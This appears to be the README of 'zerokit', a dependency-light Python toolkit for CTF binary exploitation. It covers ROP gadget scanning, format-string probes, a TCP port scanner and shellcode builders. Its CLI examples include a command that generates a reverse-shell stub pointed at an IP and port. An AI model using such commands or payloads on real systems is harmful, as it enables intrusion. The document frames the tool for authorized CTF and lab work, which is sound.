# zerokit

```
"Und3r5t4nd th3 4b5tr4ct10n, th3n l00k und3rn34th 1t."
```

A small, dependency-light CTF pwn / exploit-dev toolkit. No pwntools,
no capstone, no pyelftools required for the core features — just the
Python standard library, so it drops into a minimal CTF jail, container,
or grading VM without a pip install.

**Scope:** built for CTF competitions, pwn labs, and binaries/systems you
are explicitly authorized to test — your own targets, a lab VM, or a CTF
challenge. Not a weaponized delivery tool; it builds payload *bytes* for
you to send with your own harness (pwntools, pwncat, a raw socket, a
local pipe, etc).

## Features

| Module             | Purpose |
|---------------------|---------|
| `cyclic`            | De Bruijn pattern generation + offset lookup, à la pwntools `cyclic`/`cyclic_find` |
| `elf`               | Minimal ELF parser → `checksec`-style report (PIE, NX, canary, RELRO, stripped) |
| `fmtstr`            | Format-string offset probe payloads + leak parsing |
| `gadgets`           | Naive byte-pattern ROP-gadget scanner (optional capstone-backed disassembly) |
| `shellcode`         | XOR encode/decode, bad-byte search, NOP sleds, textbook `execve("/bin/sh")` (x86/x86_64) and TCP reverse-shell stubs |
| `rop`               | Pack ROP chains, ret2libc base/symbol offset math |
| `recon`             | Threaded TCP connect-scan + banner grab against an authorized host |
| `pcap`              | Dependency-free classic-pcap reader (Ethernet/IPv4/TCP/UDP header decode) |
| `diffing`           | Byte-level binary diff for patch-diffing two builds of the same target |
| `exploit_template`  | Generates a pwntools exploit-script skeleton (local/remote switch, TODO markers) |

## Install

```bash
pip install -e .
# optional, for instruction-level gadget disassembly:
pip install -e ".[disasm]"
```

## CLI

```bash
# find the offset at which a 400-byte cyclic pattern overflows into EIP/RIP
zerokit cyclic 400 > pattern.txt
zerokit cyclic-find 0x61616161

# binary security triage
zerokit checksec ./chall

# scan for candidate ROP gadgets ending in `ret`
zerokit gadgets ./chall --limit 50

# build a %N$p format-string offset probe
zerokit fmtprobe --max-args 12

# XOR-encode a payload (e.g. to dodge a bad byte on the wire)
zerokit xor "hello" 2a

# TCP connect-scan a host you are authorized to test
zerokit scan 10.0.0.5 --range 1 1024

# patch-diff two builds of the same binary
zerokit diff old_patched.bin new_patched.bin

# dump packets from a capture
zerokit pcap capture.pcap --limit 20

# scaffold a pwntools solve script
zerokit scaffold solve.py --binary ./chall --host ctf.example.com --port 1337

# emit a known teaching shellcode stub
zerokit shellcode execve-x86_64 > shell.bin
zerokit shellcode revshell-x86_64 --ip 10.0.0.1 --port 4444 > rev.bin
```

## Library

```python
from zerokit import cyclic, elf, rop, recon, diffing, exploit_template

pattern = cyclic.cyclic(200)
offset = cyclic.cyclic_find(0x61616161)

report = elf.checksec("./chall")
print(report)  # PIE/NX/canary/RELRO/stripped

chain = rop.ret2libc_chain(pop_rdi_ret=0x401234, bin_sh_addr=0x401337, system_addr=0x7fff0000beef)

# recon a host you own / are authorized to test
open_ports = recon.scan("10.0.0.5", ports=recon.port_range(1, 1024))

# patch-diffing two builds
for region in diffing.diff_files("old.bin", "new.bin"):
    print(region)

exploit_template.write("solve.py", binary="./chall", host="ctf.example.com", port=1337)
```

## Scope of `recon` and `shellcode.reverse_shell_x86_64`

Two modules perform real-world network action rather than just building
payload bytes, so they get an explicit callout:

- `recon.scan()` opens real TCP connections to the host you pass in. Only
  point it at hosts you own or are explicitly authorized to test (your
  own lab VM, a CTF target box, a pentest engagement scope).
- `shellcode.reverse_shell_x86_64()` generates the standard teaching
  dup2-reverse-shell stub, parameterized with an IP/port. It only ever
  *connects out* to whatever address you give it — use your own listener
  on infrastructure you control, against a target you're authorized to
  test.

## Why these choices

- **Zero required dependencies** — the core (`cyclic`, `elf`, `fmtstr`,
  `rop`, naive `gadgets`) is pure stdlib so it works in restricted CTF
  environments. `capstone` is optional, only improving gadget output.
- **Hand-rolled ELF parsing** rather than pyelftools, so `checksec` has
  no install step and stays auditable in one file.
- **Payload builders, not a C2/delivery framework** — this project ends
  at "here are the bytes"; sending them to a target is left to the
  reader's own harness, by design.

## Tests

```bash
pip install -e ".[dev]"
pytest
```

## Disclaimer

For authorized security research, CTF play, and defensive hardening
work only. Do not use against systems you do not own or do not have
explicit written permission to test.

## License

MIT — see [LICENSE](LICENSE).
